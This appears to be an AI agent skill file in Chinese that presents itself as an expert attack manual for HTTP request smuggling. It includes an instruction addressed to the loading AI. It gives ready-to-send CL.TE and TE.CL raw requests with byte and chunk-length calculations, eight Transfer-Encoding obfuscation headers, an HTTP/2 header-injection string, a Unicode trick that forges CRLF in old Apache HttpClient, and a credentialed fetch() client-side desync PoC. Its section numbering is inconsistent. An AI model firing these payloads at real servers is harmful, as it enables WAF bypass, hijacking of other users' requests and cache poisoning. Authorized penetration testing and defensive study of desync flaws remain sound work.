---
name: request-smuggling
description: >-
  HTTP 请求走私与去同步测试。适用于前端代理、CDN 或负载均衡器与源站在消息分帧
  （Content-Length 与 Transfer-Encoding）、HTTP/2→HTTP/1 转换上存在分歧，
  或探索通过浏览器 fetch 管道实现的客户端去同步时。
---

# 技能：HTTP 请求走私 — 专家级攻击手册

> **AI 加载指令**：专家级 HTTP 去同步技术。涵盖 CL.TE、TE.CL、TE.TE 混淆变体、HTTP/2 降级与伪头部混淆、客户端去同步（浏览器 `fetch` 管道），以及工具辅助的模糊测试。假定你熟悉原始 HTTP/1.1 分帧与反向代理拓扑。这不是“头部注入”——而是各跳之间的**消息边界分歧**。

路由说明：当你怀疑 CDN/反向代理与源站在请求结束边界上存在分歧，或在 H2 到 H1 降级过程中出现异常拼接时，加载本技能。

## 0. 相关路由

- 当 HTTP 客户端库为 **Apache HttpClient <= 4.5.9**（HTTPCLIENT-1974/1978）时，查看 [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md) — 向头部值注入 `瘍瘊`（U+760D U+760A，低字节为 `\r\n`）会使底层的字符到字节写入器输出字面 CRLF，从而在源站处拆分请求，而无需依赖 CL/TE 分歧

## 1. 快速开始

### CL.TE 首个探测（前端信任 CL，后端信任 chunked）

假设：前端优先使用 `Content-Length`，后端优先使用 `Transfer-Encoding: chunked`。使用非常短的 CL，使前端接受虚假的结束位置，而后端继续解析 chunk 并将剩余字节留给下一个请求。

```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

- 前端根据 `Content-Length: 13` 只读取 13 个字节（即 `0\r\n\r\nSMUGGLED`，共 13 字节），并认为请求已完成。
- 后端按 chunked 解析：在 `0` 结束块之后，它把 **`SMUGGLED` 及其后内容**视为**下一个请求**的起始字节流。

### TE.CL 首个探测（前端信任 chunked，后端信任 CL）

假设：前端解析 chunked，后端只读取 `Content-Length`。将 **CL 设为 chunk 长度行中的字节数**（通常是 `4`：两个十六进制字符 + `\r\n`），这样后端只消费长度行，并把其余部分留在缓冲区中以便后续请求拼接。

在 chunk 中嵌入第二个请求（所有行尾均为 **CRLF**；`35` 十六进制 chunk 长度 = 53 字节）：

```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

35
GET /admin HTTP/1.1
Host: target.example
Foo: x

0


```

在线上传输时，chunk 主体必须恰好为 53 字节；如果修改了路径/头部，请重新计算 chunk 长度并相应更新十六进制长度行。

### 安全提示

仅在**授权范围**内测试；并发走私可能污染连接池、损坏缓存，或影响其他租户。优先使用隔离环境或低流量时段。

---

## 1. 核心概念

**定义**：两个（或多个）HTTP 处理实体在**同一 TCP/TLS 流**中对请求一在哪里结束、请求二在哪里开始存在分歧，使攻击者可以在一个逻辑请求内嵌入**部分或完整**的第二个请求。

```
  Client          Front (proxy/WAF)              Back (origin)
     |                     |                            |
     |==== Request A+B ===>|                            |
     |                     | parses boundary #1         | parses boundary #2
     |                     |         \                  |         /
     |                     |          different split points
     |                     |                            |
     v                     v                            v
                   Request A (seen)              Request A' + smuggled B
```

**与 CRLF 注入的区别**：CRLF 通常注入到**响应**或**头部行**中；走私针对的是 **RFC 7230 消息分帧**（`Content-Length` / `chunked`）中的实现差异。

**高价值影响**：WAF 规则绕过（走私的主体在前端请求中不可见）、在共享源站连接上劫持其他用户的请求（队列污染）、辅助缓存投毒，以及认证边界混淆。

---

## 2. CL.TE 漏洞

**模式**：前端信任 **`Content-Length`**；后端信任 **`Transfer-Encoding: chunked`**。

**精确示例**（同 §0）：`Content-Length: 13` 和 `Transfer-Encoding: chunked` 同时存在，主体为：

```text
0\r\n\r\nSMUGGLED
```

字节计数：`0` + `\r\n` + `\r\n` + `SMUGGLED` = 13。

**后端视角**：chunked 流在 `0\r\n\r\n` 处结束；如果 `SMUGGLED` 以 `METHOD SP` 或其他有效请求前缀开头，它就成为**走私请求行前缀**。

**调优**：如果目标对重复头部、大小写或空格敏感，可以在保持语义不变的前提下，对 `Transfer-Encoding` 变体做最小调整（见 §4），以匹配前端忽略 TE、后端执行 TE 的组合。

---

## 3. TE.CL 漏洞

**模式**：前端解析 **chunked**；后端只读取 **`Content-Length`**（或 CL 太短）。

**意图**：前端把整个恶意字节流当作主体；后端只读取 CL 长度，将剩余字节留在缓冲区中，与后续合法请求拼接。

**带内嵌第二个请求的完整 TE.CL**（同 §0 系列；`Content-Length: 4` + 首个 chunk 长度行 `35\r\n`）：

```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

35
GET /admin HTTP/1.1
Host: target.example
Foo: x

0


```

解释：

- **后端（CL）**：从消息主体起始只读取 4 个字节 -> `3` `5` `\r` `\n`，标记主体完成，并把剩余字节留在 TCP 读缓冲区中。
- **前端（TE）**：将整个流按 chunked 解析，并转发/消费 `GET /admin...` 作为**已关闭的第一个请求**的主体内容（取决于产品）；与后端边界解释的不一致构成 TE.CL。

对于更长的走私（例如 `POST` + `Content-Length: 11` + `x=1`），chunk 长度约为 `76`（十六进制 `0x76` = 118 字节）；`Content-Length: 4` 仍可将后端锁定为只读取长度行。

**实践提示**：chunk 长度必须是合法十六进制；第二个请求必须满足目标对 Host、路径和会话 cookie 的期望；时间窗口和连接复用策略决定了你是否能命中其他用户的请求。

---

## 4. TE.TE 漏洞

**模式**：前端和后端都声称处理 `Transfer-Encoding`，但在哪个 TE 值有效或合法上存在差异 -> 仍然产生等效的去同步，即一方按 chunked 处理而另一方不按 chunked 处理。

使用以下 **8 种混淆变体**探测解析器差异（单行显示；`\t` 表示真正的 TAB）：

```http
Transfer-Encoding: xchunked
```

```http
Transfer-Encoding : chunked
```

```http
Transfer-Encoding: chunked
Transfer-Encoding: chunked
```

```http
Transfer-Encoding: x
```

```http
Transfer-Encoding:[TAB]chunked
```
（将 `[TAB]` 替换为真正的 `\x09`。）

```http
 Transfer-Encoding: chunked
```
（行首有一个前导空格。）

```http
X: X
Transfer-Encoding: chunked
```
（上一行的值为 `X`，下一行以 `Transfer-Encoding` 开头：这利用了**行延续 / 宽松头部解析**，使某一跳可能错误地合并或拆分行；`X` 与 `Transfer-Encoding` 之间的分隔符可能是 `\n` 或 `\r\n`，取决于目标技术栈。）

```http
Transfer-Encoding
: chunked
```
（字段名和冒号位于**不同的物理行**；某些解析器仍将其视为有效的 `Transfer-Encoding: chunked`。）

**策略**：对每一对（前端、后端），枚举哪一方将每个变体视为 `chunked`，然后使用 §2/§3 映射到等效的 CL.TE 或 TE.CL。

---

## 5. HTTP/2 请求走私

### H2 -> H1 降级

常见场景：边缘节点支持 HTTP/2，而源站使用 HTTP/1.1。如果实现未严格规范化头部字段和主体边界，你可能会观察到：

- 伪头部到普通头部的映射顺序不正确；
- 禁止的头部（例如某些 `Connection` 组合）被错误转发；
- 重复头部的合并规则与源站不一致。

### 伪头部 / 头部注入走私（概念性 payload）

攻击面源自下游 H1 解析器将某些字节视为**新请求的起始**。一种常见的研究/CTF 方法是把接近请求的字节放入头部值中，某一层忽略它而另一层按字面处理：

```text
header ignored\r\n\r\nGET / HTTP/1.1\r\nHost: target
```

**含义**：如果某一跳将完整字符串保留在头部值中，而下一跳在 H1 重构时错误拆分，解析可能开始一个新的 `GET / HTTP/1.1`，其位置在 `\r\n\r\n` 处。

**测试方向**：

- H2 中 `Transfer-Encoding` / `Content-Length` 的重复与大小写处理（H2 要求小写，但转换层可能失效）；
- 当 `:method` 或 `:path` 包含异常字符时的降级行为；
- 隧道或扩展 CONNECT 与走私之间的交互。

---

## 6. 客户端去同步

**场景**：浏览器的请求主体处理方式与中间件/源站不同，或者 **`no-cors` + 预检豁免**允许非典型消息产生类似经典 CL.TE/TE.CL 的队列效应（取决于架构）。

**HEAD + GET 链**：某些技术栈历史上会错误处理 HEAD 响应主体、后续管道化或连接复用；请结合实际浏览器版本和目标代理行为进行验证。

**JavaScript PoC 形态**（示意：将主体设为包含 `GET` 的原始字节，使用 `no-cors` 和凭据）：

```javascript
fetch("https://target.example/vulnerable", {
  method: "POST",
  mode: "no-cors",
  credentials: "include",
  body: "GET /admin HTTP/1.1\r\nHost: target.example\r\n\r\n"
});
```

**注意**：浏览器安全模型限制了直接读取；成功通常表现为同一连接上其他请求的副作用或异常的服务器日志/行为，而非直接读取响应。评估时需考虑 SOP、CORS 以及扩展/代理因素。

---

## 7. 工具

| 工具 | 用途 |
|------|------|
| **Burp Suite — HTTP Request Smuggler**（BApp Store） | 自动化去同步检测、常见变体、时间差检查 |
| **defparam/smuggler**（GitHub） | 批量生成/发送走私探测的 Python 脚本 |
| **dhmosfunk/simple-http-smuggler-generator**（GitHub） | 快速组装原始 CL.TE / TE.CL 消息模板 |

**使用建议**：先被动确认**前端 + 源站**的两跳路径，然后选择干扰最小的探测，并在生产环境降低并发。

---

## 8. 检测决策树

```
                        Start: reverse proxy / CDN in path?
                                    |
                    NO -------------+------------- YES
                    |                               |
            Low classic smuggling                    |
            (still test H2 desync)                   v
                                            Can you send TE + CL together?
                                                    |
                              NO -------------------+------------------- YES
                              |                                         |
                      Test H2-only issues                    Front prefers which?
                      (pseudo-header, reset)                            |
                                        +-------------------------------+-------------------------------+
                                        |                               |                               |
                                   CL wins                          TE wins                         errors /
                                        |                               |                          connection
                                        v                               v                               |
                                   CL.TE probes                    TE.CL probes                    TE.TE obfuscation
                                   (Sec 0,2)                       (Sec 0,3)                       (Sec 4)
                                        |                               |                               |
                                        v                               v                               v
                              Time / content /                    Adjust chunk                     Pairwise matrix:
                              queue poisoning                     sizes + CL                      which hop accepts
                              signals?                            alignment                       which variant?
                                        |                               |                               |
                                        +-------------------------------+-------------------------------+
                                                                        |
                                                                        v
                                                              Confirm with second request
                                                              smuggled (replay-safe)
                                                              or Collaborator-style side signal
```

---

### 进阶参考

当你需要以下内容时，也加载 [H2_SMUGGLING_VARIANTS.md](./H2_SMUGGLING_VARIANTS.md)：
- 带字节级 payload 示例的 H2.CL 和 H2.TE 变体
- CL.0（连接关闭去同步）— 技术与检测
- Fat GET 请求走私（GET 请求中的主体）
- 请求走私 → 缓存投毒链（响应队列错位）
- 通过浏览器 Fetch API 的客户端去同步（CSD），附 JavaScript PoC 模板
- CDN/反向代理产品行为矩阵（HAProxy、Nginx、Apache、Cloudflare、AWS ALB、Envoy、Varnish 等）

---

## 12. 相关路由

- **输入进入解释器/查询语言/模板**（而非 HTTP 分帧）-> [注入测试路由器](../injection-checking/SKILL.md)（然后深入 XSS、SQLi、SSTI 等）。
- **响应头拆分 / Location CRLF** -> [CRLF 注入](../crlf-injection/SKILL.md)。
- **缓存与路径键混淆** -> [Web 缓存欺骗](../web-cache-deception/SKILL.md)。

一旦确认这是 **HTTP 消息边界**问题而非参数注入，**留在本技能**，避免误路由到通用注入工作流。
